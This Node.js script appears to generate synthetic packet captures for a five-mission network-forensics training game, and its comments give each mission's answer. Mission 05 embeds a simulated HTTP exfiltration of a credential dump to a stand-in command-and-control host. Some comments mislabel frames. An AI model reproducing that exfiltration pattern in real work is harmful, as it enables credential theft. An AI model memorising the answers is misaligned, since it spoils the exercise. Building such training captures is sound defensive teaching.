const fs = require('fs');
const path = require('path');

// Ensure output directories
[1, 2, 3, 4, 5].forEach(i => {
  fs.mkdirSync(`public/pcaps/mission-0${i}`, { recursive: true });
});

// PCAP Global Header (24 bytes)
function buildPcapHeader() {
  const buf = Buffer.alloc(24);
  buf.writeUInt32LE(0xa1b2c3d4, 0); // Magic (Standard libpcap)
  buf.writeUInt16LE(2, 4);          // Major
  buf.writeUInt16LE(4, 6);          // Minor
  buf.writeInt32LE(0, 8);           // Timezone
  buf.writeUInt32LE(0, 12);         // Sigfigs
  buf.writeUInt32LE(65535, 16);      // Snaplen
  buf.writeUInt32LE(1, 20);         // LinkType: Ethernet (1)
  return buf;
}

// Convert IP string to 4-byte buffer
function ipToBuf(ip) {
  return Buffer.from(ip.split('.').map(Number));
}

// Convert MAC string to 6-byte buffer
function macToBuf(mac) {
  return Buffer.from(mac.split(':').map(h => parseInt(h, 16)));
}

// Calculate standard internet checksum (RFC 1071)
function checksum(buf) {
  let sum = 0;
  for (let i = 0; i < buf.length - 1; i += 2) {
    sum += buf.readUInt16BE(i);
  }
  if (buf.length % 2 === 1) {
    sum += buf[buf.length - 1] << 8;
  }
  while (sum >> 16) {
    sum = (sum & 0xffff) + (sum >> 16);
  }
  return (~sum) & 0xffff;
}

// Build Ethernet + IPv4 Frame
function buildIpPacket(opts) {
  const {
    srcMac = '00:11:22:33:44:55',
    dstMac = 'aa:bb:cc:dd:ee:ff',
    srcIp,
    dstIp,
    protocol, // 1: ICMP, 6: TCP, 17: UDP
    payload = Buffer.alloc(0),
    ttl = 64,
    identification = 0x1234,
  } = opts;

  // Ethernet header (14 bytes)
  const eth = Buffer.concat([
    macToBuf(dstMac),
    macToBuf(srcMac),
    Buffer.from([0x08, 0x00]) // IPv4
  ]);

  // IP header (20 bytes)
  const ipHeader = Buffer.alloc(20);
  ipHeader[0] = 0x45; // Version 4, IHL 5 (20 bytes)
  ipHeader[1] = 0x00; // DSCP / ECN
  const totalLength = 20 + payload.length;
  ipHeader.writeUInt16BE(totalLength, 2);
  ipHeader.writeUInt16BE(identification, 4);
  ipHeader.writeUInt16BE(0x4000, 6); // Flags: Don't Fragment
  ipHeader[8] = ttl;
  ipHeader[9] = protocol;
  ipHeader.writeUInt16BE(0, 10); // Clear checksum before calc
  ipToBuf(srcIp).copy(ipHeader, 12);
  ipToBuf(dstIp).copy(ipHeader, 16);

  const ipCksum = checksum(ipHeader);
  ipHeader.writeUInt16BE(ipCksum, 10);

  return Buffer.concat([eth, ipHeader, payload]);
}

// Build ICMP Echo Request / Reply
function buildIcmp(type, code, id, seq, data = 'abcdefghijklmnopqrstuvwabcdefghi') {
  const icmpHeader = Buffer.alloc(8);
  icmpHeader[0] = type; // 8: request, 0: reply
  icmpHeader[1] = code;
  icmpHeader.writeUInt16BE(0, 2); // Checksum
  icmpHeader.writeUInt16BE(id, 4);
  icmpHeader.writeUInt16BE(seq, 6);

  const dataBuf = Buffer.from(data);
  const fullIcmp = Buffer.concat([icmpHeader, dataBuf]);
  const ck = checksum(fullIcmp);
  fullIcmp.writeUInt16BE(ck, 2);
  return fullIcmp;
}

// Build UDP packet
function buildUdp(srcPort, dstPort, data = Buffer.alloc(0)) {
  const udp = Buffer.alloc(8);
  udp.writeUInt16BE(srcPort, 0);
  udp.writeUInt16BE(dstPort, 2);
  udp.writeUInt16BE(8 + data.length, 4);
  udp.writeUInt16BE(0, 6); // Optional checksum
  return Buffer.concat([udp, data]);
}

// Build DNS Question + Answer packet
function buildDnsPacket(txId, isResponse, queryDomain, answerIp = null) {
  // DNS Header (12 bytes)
  const header = Buffer.alloc(12);
  header.writeUInt16BE(txId, 0);
  header.writeUInt16BE(isResponse ? 0x8180 : 0x0100, 2); // Flags: Standard query (0x0100) or response (0x8180)
  header.writeUInt16BE(1, 4); // Questions: 1
  header.writeUInt16BE(isResponse && answerIp ? 1 : 0, 6); // Answer RRs
  header.writeUInt16BE(0, 8); // Authority RRs
  header.writeUInt16BE(0, 10); // Additional RRs

  // Encode domain name in DNS format (e.g. 6google3com0)
  const parts = queryDomain.split('.');
  const qNameBuffers = [];
  for (const p of parts) {
    qNameBuffers.push(Buffer.from([p.length]));
    qNameBuffers.push(Buffer.from(p));
  }
  qNameBuffers.push(Buffer.from([0x00])); // End of name
  const qTypeAndClass = Buffer.from([0x00, 0x01, 0x00, 0x01]); // Type A (1), Class IN (1)
  const question = Buffer.concat([...qNameBuffers, qTypeAndClass]);

  let answer = Buffer.alloc(0);
  if (isResponse && answerIp) {
    // Name pointer: 0xc00c (points to offset 12, start of question)
    const ansHeader = Buffer.alloc(12);
    ansHeader[0] = 0xc0;
    ansHeader[1] = 0x0c;
    ansHeader.writeUInt16BE(0x0001, 2); // Type A (1)
    ansHeader.writeUInt16BE(0x0001, 4); // Class IN (1)
    ansHeader.writeUInt32BE(300, 6);    // TTL: 300 seconds
    ansHeader.writeUInt16BE(4, 10);     // Data length: 4 bytes (IPv4)
    const ipBuf = ipToBuf(answerIp);
    answer = Buffer.concat([ansHeader, ipBuf]);
  }

  return Buffer.concat([header, question, answer]);
}

// Build TCP Segment
function buildTcp(opts) {
  const {
    srcPort,
    dstPort,
    seq,
    ack = 0,
    flags, // { syn, ack, fin, rst, psh }
    window = 64240,
    payload = Buffer.alloc(0)
  } = opts;

  const tcp = Buffer.alloc(20);
  tcp.writeUInt16BE(srcPort, 0);
  tcp.writeUInt16BE(dstPort, 2);
  tcp.writeUInt32BE(seq, 4);
  tcp.writeUInt32BE(ack, 8);

  let flagByte = 0;
  if (flags.fin) flagByte |= 0x01;
  if (flags.syn) flagByte |= 0x02;
  if (flags.rst) flagByte |= 0x04;
  if (flags.psh) flagByte |= 0x08;
  if (flags.ack) flagByte |= 0x10;
  if (flags.urg) flagByte |= 0x20;

  tcp[12] = 0x50; // Header length = 5 (20 bytes)
  tcp[13] = flagByte;
  tcp.writeUInt16BE(window, 14);
  tcp.writeUInt16BE(0, 16); // Checksum
  tcp.writeUInt16BE(0, 18); // Urgent pointer

  return Buffer.concat([tcp, payload]);
}

// Package frames into PCAP format with relative time offsets
function compilePcap(frames) {
  const globalHdr = buildPcapHeader();
  const baseTime = 1710000000;

  const packetBuffers = frames.map((f, idx) => {
    const pktHdr = Buffer.alloc(16);
    const tsSec = baseTime + Math.floor(f.time);
    const tsUsec = Math.floor((f.time % 1) * 1000000);

    pktHdr.writeUInt32LE(tsSec, 0);
    pktHdr.writeUInt32LE(tsUsec, 4);
    pktHdr.writeUInt32LE(f.data.length, 8);
    pktHdr.writeUInt32LE(f.data.length, 12);
    return Buffer.concat([pktHdr, f.data]);
  });

  return Buffer.concat([globalHdr, ...packetBuffers]);
}

// ==========================================
// MISSION 01: PACKET RADAR
// Target: Packet sent from 192.168.10.20 uses ICMP!
// ==========================================
console.log('Generating Mission 01: Packet Radar...');
const m1Frames = [
  // 1. ARP query
  { time: 0.001, data: buildIpPacket({ srcIp: '192.168.10.15', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(54231, 53, buildDnsPacket(0x1001, false, 'gateway.internal')) }) },
  // 2. DNS response
  { time: 0.015, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.10.15', protocol: 17, payload: buildUdp(53, 54231, buildDnsPacket(0x1001, true, 'gateway.internal', '192.168.10.1')) }) },
  // 3. TCP SYN from .15
  { time: 0.034, data: buildIpPacket({ srcIp: '192.168.10.15', dstIp: '192.168.10.1', protocol: 6, payload: buildTcp({ srcPort: 49200, dstPort: 80, seq: 1000, flags: { syn: 1 } }) }) },
  // 4. TCP SYN-ACK
  { time: 0.035, data: buildIpPacket({ srcIp: '192.168.10.1', dstIp: '192.168.10.15', protocol: 6, payload: buildTcp({ srcPort: 80, dstPort: 49200, seq: 5000, ack: 1001, flags: { syn: 1, ack: 1 } }) }) },
  // 5. TCP ACK
  { time: 0.036, data: buildIpPacket({ srcIp: '192.168.10.15', dstIp: '192.168.10.1', protocol: 6, payload: buildTcp({ srcPort: 49200, dstPort: 80, seq: 1001, ack: 5001, flags: { ack: 1 } }) }) },
  // 6. TARGET CHALLENGE PACKET: Sent from 192.168.10.20 to 192.168.10.50 -> ICMP!
  { time: 0.120, data: buildIpPacket({ srcIp: '192.168.10.20', dstIp: '192.168.10.50', protocol: 1, payload: buildIcmp(8, 0, 0x0001, 1, 'PacketRadarReconTelemetry') }) },
  // 7. ICMP Echo Reply
  { time: 0.122, data: buildIpPacket({ srcIp: '192.168.10.50', dstIp: '192.168.10.20', protocol: 1, payload: buildIcmp(0, 0, 0x0001, 1, 'PacketRadarReconTelemetry') }) },
  // 8. Background UDP
  { time: 0.200, data: buildIpPacket({ srcIp: '192.168.10.99', dstIp: '192.168.10.255', protocol: 17, payload: buildUdp(137, 137, Buffer.from('NetBIOS-Broadcast-Name-Service')) }) },
  // 9. DNS query
  { time: 0.350, data: buildIpPacket({ srcIp: '192.168.10.15', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(54232, 53, buildDnsPacket(0x1002, false, 'cyberlab.internal')) }) },
  // 10. DNS response
  { time: 0.362, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.10.15', protocol: 17, payload: buildUdp(53, 54232, buildDnsPacket(0x1002, true, 'cyberlab.internal', '10.0.0.5')) }) },
];
fs.writeFileSync('public/pcaps/mission-01/packet-radar.pcapng', compilePcap(m1Frames));

// ==========================================
// MISSION 02: PROTOCOL HUNT
// Target: Filter icmp -> Source is 192.168.1.45!
// ==========================================
console.log('Generating Mission 02: Protocol Hunt...');
const m2Frames = [
  { time: 0.005, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '192.168.1.1', protocol: 6, payload: buildTcp({ srcPort: 51234, dstPort: 443, seq: 100, flags: { syn: 1 } }) }) },
  { time: 0.007, data: buildIpPacket({ srcIp: '192.168.1.1', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 443, dstPort: 51234, seq: 800, ack: 101, flags: { syn: 1, ack: 1 } }) }) },
  { time: 0.008, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '192.168.1.1', protocol: 6, payload: buildTcp({ srcPort: 51234, dstPort: 443, seq: 101, ack: 801, flags: { ack: 1 } }) }) },
  // DNS queries
  { time: 0.040, data: buildIpPacket({ srcIp: '192.168.1.15', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(53100, 53, buildDnsPacket(0x2001, false, 'cloud.provider.com')) }) },
  { time: 0.055, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.1.15', protocol: 17, payload: buildUdp(53, 53100, buildDnsPacket(0x2001, true, 'cloud.provider.com', '104.20.10.1')) }) },
  // TARGET ICMP: Source 192.168.1.45!
  { time: 0.102, data: buildIpPacket({ srcIp: '192.168.1.45', dstIp: '192.168.1.1', protocol: 1, payload: buildIcmp(8, 0, 0x0445, 1, 'ICMPEchoFloodTestNode45') }) },
  { time: 0.104, data: buildIpPacket({ srcIp: '192.168.1.1', dstIp: '192.168.1.45', protocol: 1, payload: buildIcmp(0, 0, 0x0445, 1, 'ICMPEchoFloodTestNode45') }) },
  { time: 0.201, data: buildIpPacket({ srcIp: '192.168.1.45', dstIp: '192.168.1.1', protocol: 1, payload: buildIcmp(8, 0, 0x0445, 2, 'ICMPEchoFloodTestNode45') }) },
  { time: 0.203, data: buildIpPacket({ srcIp: '192.168.1.1', dstIp: '192.168.1.45', protocol: 1, payload: buildIcmp(0, 0, 0x0445, 2, 'ICMPEchoFloodTestNode45') }) },
  // Background UDP traffic
  { time: 0.310, data: buildIpPacket({ srcIp: '192.168.1.20', dstIp: '239.255.255.250', protocol: 17, payload: buildUdp(1900, 1900, Buffer.from('M-SEARCH * HTTP/1.1\r\nHost: 239.255.255.250:1900\r\n\r\n')) }) },
  { time: 0.450, data: buildIpPacket({ srcIp: '192.168.1.15', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(53101, 53, buildDnsPacket(0x2002, false, 'security.repo.org')) }) },
  { time: 0.465, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.1.15', protocol: 17, payload: buildUdp(53, 53101, buildDnsPacket(0x2002, true, 'security.repo.org', '151.101.1.69')) }) },
];
fs.writeFileSync('public/pcaps/mission-02/protocol-hunt.pcapng', compilePcap(m2Frames));

// ==========================================
// MISSION 03: DNS DETECTIVE
// Target: update-server.cyberlab.internal -> 10.240.12.88
// ==========================================
console.log('Generating Mission 03: DNS Detective...');
const m3Frames = [
  { time: 0.010, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(59120, 53, buildDnsPacket(0x3001, false, 'microsoft.com')) }) },
  { time: 0.024, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.1.10', protocol: 17, payload: buildUdp(53, 59120, buildDnsPacket(0x3001, true, 'microsoft.com', '20.112.52.29')) }) },
  // TARGET DNS QUERY: update-server.cyberlab.internal
  { time: 0.105, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(59121, 53, buildDnsPacket(0x3002, false, 'update-server.cyberlab.internal')) }) },
  // TARGET DNS RESPONSE: Answer A = 10.240.12.88
  { time: 0.122, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.1.10', protocol: 17, payload: buildUdp(53, 59121, buildDnsPacket(0x3002, true, 'update-server.cyberlab.internal', '10.240.12.88')) }) },
  // Subsequent connection
  { time: 0.150, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '10.240.12.88', protocol: 6, payload: buildTcp({ srcPort: 48990, dstPort: 80, seq: 1, flags: { syn: 1 } }) }) },
  { time: 0.155, data: buildIpPacket({ srcIp: '10.240.12.88', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 80, dstPort: 48990, seq: 500, ack: 2, flags: { syn: 1, ack: 1 } }) }) },
  { time: 0.157, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '10.240.12.88', protocol: 6, payload: buildTcp({ srcPort: 48990, dstPort: 80, seq: 2, ack: 501, flags: { ack: 1 } }) }) },
  { time: 0.170, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '10.240.12.88', protocol: 6, payload: buildTcp({ srcPort: 48990, dstPort: 80, seq: 2, ack: 501, flags: { psh: 1, ack: 1 }, payload: Buffer.from('GET /payload.bin HTTP/1.1\r\nHost: update-server.cyberlab.internal\r\n\r\n') }) }) },
];
fs.writeFileSync('public/pcaps/mission-03/dns-detective.pcapng', compilePcap(m3Frames));

// ==========================================
// MISSION 04: TCP TRACKER
// Target: Three-way handshake to Port 443!
// ==========================================
console.log('Generating Mission 04: TCP Tracker...');
const m4Frames = [
  // Noise packet
  { time: 0.002, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(60010, 53, buildDnsPacket(0x4001, false, 'secure-repo.internal')) }) },
  { time: 0.012, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.1.10', protocol: 17, payload: buildUdp(53, 60010, buildDnsPacket(0x4001, true, 'secure-repo.internal', '10.0.0.1')) }) },
  // THREE-WAY HANDSHAKE (Frames 3, 4, 5)
  // Frame 3: SYN -> Port 443
  { time: 0.050, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '10.0.0.1', protocol: 6, payload: buildTcp({ srcPort: 54321, dstPort: 443, seq: 1000000, ack: 0, flags: { syn: 1 } }) }) },
  // Frame 4: SYN-ACK <- Port 443
  { time: 0.054, data: buildIpPacket({ srcIp: '10.0.0.1', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 443, dstPort: 54321, seq: 2000000, ack: 1000001, flags: { syn: 1, ack: 1 } }) }) },
  // Frame 5: ACK -> Port 443
  { time: 0.056, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '10.0.0.1', protocol: 6, payload: buildTcp({ srcPort: 54321, dstPort: 443, seq: 1000001, ack: 2000001, flags: { ack: 1 } }) }) },
  // TLS Client Hello
  { time: 0.070, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '10.0.0.1', protocol: 6, payload: buildTcp({ srcPort: 54321, dstPort: 443, seq: 1000001, ack: 2000001, flags: { psh: 1, ack: 1 }, payload: Buffer.from([0x16, 0x03, 0x03, 0x00, 0x55, 0x01, 0x00, 0x00, 0x51]) }) }) },
  // TLS Server Hello
  { time: 0.078, data: buildIpPacket({ srcIp: '10.0.0.1', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 443, dstPort: 54321, seq: 2000001, ack: 1000088, flags: { psh: 1, ack: 1 }, payload: Buffer.from([0x16, 0x03, 0x03, 0x00, 0x5a, 0x02, 0x00, 0x00, 0x56]) }) }) },
  // Teardown FIN
  { time: 0.200, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '10.0.0.1', protocol: 6, payload: buildTcp({ srcPort: 54321, dstPort: 443, seq: 1000088, ack: 2000178, flags: { fin: 1, ack: 1 } }) }) },
  { time: 0.204, data: buildIpPacket({ srcIp: '10.0.0.1', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 443, dstPort: 54321, seq: 2000178, ack: 1000089, flags: { ack: 1 } }) }) },
];
fs.writeFileSync('public/pcaps/mission-04/tcp-tracker.pcapng', compilePcap(m4Frames));

// ==========================================
// MISSION 05: SUSPICIOUS PACKET
// Target: Stream on port 8443 contains FLAG{PACKET_MASTER_HUNTER_2026}
// ==========================================
console.log('Generating Mission 05: Suspicious Packet...');
const m5Frames = [
  // Background innocent DNS
  { time: 0.010, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '8.8.8.8', protocol: 17, payload: buildUdp(55000, 53, buildDnsPacket(0x5001, false, 'c2-beacon.darkweb.net')) }) },
  { time: 0.022, data: buildIpPacket({ srcIp: '8.8.8.8', dstIp: '192.168.1.10', protocol: 17, payload: buildUdp(53, 55000, buildDnsPacket(0x5001, true, 'c2-beacon.darkweb.net', '198.51.100.25')) }) },
  // TCP Handshake on suspicious port 8443
  { time: 0.050, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '198.51.100.25', protocol: 6, payload: buildTcp({ srcPort: 49876, dstPort: 8443, seq: 50000, ack: 0, flags: { syn: 1 } }) }) },
  { time: 0.065, data: buildIpPacket({ srcIp: '198.51.100.25', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 8443, dstPort: 49876, seq: 90000, ack: 50001, flags: { syn: 1, ack: 1 } }) }) },
  { time: 0.066, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '198.51.100.25', protocol: 6, payload: buildTcp({ srcPort: 49876, dstPort: 8443, seq: 50001, ack: 90001, flags: { ack: 1 } }) }) },
  // EXFILTRATED PAYLOAD (Frame 6)
  {
    time: 0.095,
    data: buildIpPacket({
      srcIp: '192.168.1.10',
      dstIp: '198.51.100.25',
      protocol: 6,
      payload: buildTcp({
        srcPort: 49876,
        dstPort: 8443,
        seq: 50001,
        ack: 90001,
        flags: { psh: 1, ack: 1 },
        payload: Buffer.from(
          'POST /api/v1/exfiltrate HTTP/1.1\r\n' +
          'Host: c2-beacon.darkweb.net:8443\r\n' +
          'User-Agent: RogueOperativeAgent/3.0\r\n' +
          'Content-Type: application/json\r\n' +
          '\r\n' +
          '{"victim_id": "WS-FINANCE-04", "credential_dump": "admin:supersecret", "secret_flag": "FLAG{PACKET_MASTER_HUNTER_2026}"}\n'
        )
      })
    })
  },
  // ACK from server
  { time: 0.110, data: buildIpPacket({ srcIp: '198.51.100.25', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 8443, dstPort: 49876, seq: 90001, ack: 50280, flags: { ack: 1 } }) }) },
  // C2 Response
  {
    time: 0.125,
    data: buildIpPacket({
      srcIp: '198.51.100.25',
      dstIp: '192.168.1.10',
      protocol: 6,
      payload: buildTcp({
        srcPort: 8443,
        dstPort: 49876,
        seq: 90001,
        ack: 50280,
        flags: { psh: 1, ack: 1 },
        payload: Buffer.from('HTTP/1.1 200 OK\r\nServer: C2-Receiver\r\nContent-Length: 17\r\n\r\n{"status": "ACK"}')
      })
    })
  },
  // Teardown
  { time: 0.200, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '198.51.100.25', protocol: 6, payload: buildTcp({ srcPort: 49876, dstPort: 8443, seq: 50280, ack: 90088, flags: { fin: 1, ack: 1 } }) }) },
  { time: 0.215, data: buildIpPacket({ srcIp: '198.51.100.25', dstIp: '192.168.1.10', protocol: 6, payload: buildTcp({ srcPort: 8443, dstPort: 49876, seq: 90088, ack: 50281, flags: { fin: 1, ack: 1 } }) }) },
  { time: 0.216, data: buildIpPacket({ srcIp: '192.168.1.10', dstIp: '198.51.100.25', protocol: 6, payload: buildTcp({ srcPort: 49876, dstPort: 8443, seq: 50281, ack: 90089, flags: { ack: 1 } }) }) },
];
fs.writeFileSync('public/pcaps/mission-05/suspicious-packet.pcapng', compilePcap(m5Frames));

console.log('All 5 Mission PCAP files generated successfully!');
